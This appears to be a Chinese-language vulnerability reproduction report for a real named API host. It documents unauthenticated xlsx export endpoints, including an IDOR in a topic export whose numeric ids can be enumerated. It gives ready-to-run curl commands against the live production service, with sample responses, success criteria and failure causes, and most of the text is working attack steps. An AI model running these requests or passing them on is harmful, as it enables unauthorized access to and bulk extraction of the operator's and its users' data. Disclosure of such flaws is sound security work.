# keledge apiphp activity/export 与 topic/export 非预期导出 xlsx（topic 可 IDOR）

## 前置条件
- 无需任何登录态 / Cookie / 签名
- 目标：https://apiphp.keledge.com

## 复现

### 1) activity/export 未登录生成活动邀请排行榜导出
```bash
curl -s "https://apiphp.keledge.com/v1/api/activity/export"
```
响应：
```
HTTP 200
{"Success":true,"Code":200,"Description":"成功","Data":{"Url":"https://apiphp.keledge.com/uploads/0期活动邀请排行榜1794390432.xlsx"}}
```
随后 GET 该 xlsx → 6434 字节真实 Excel（活动邀请排行榜数据）。

### 2) topic/export 按 id 导出任意专题数据（IDOR）
```bash
curl -s "https://apiphp.keledge.com/v1/api/topic/export?id=445482986"
```
响应：
```
HTTP 200
{"Success":true,"Data":{"Url":"https://apiphp.keledge.com/uploads/消费与反诈1794390463.xlsx"}}
```
id 可枚举，任意导出指定专题数据。

## 判据
- HTTP 200 且 body 含 "Success":true + Data.Url（/uploads/*.xlsx）
- 下载该 URL 得到真实 xlsx 数据，全程无登录态

## 失败常见原因
- 接口下线/加鉴权 → 401/403
- topic id 不存在 → Success:false 或空 Data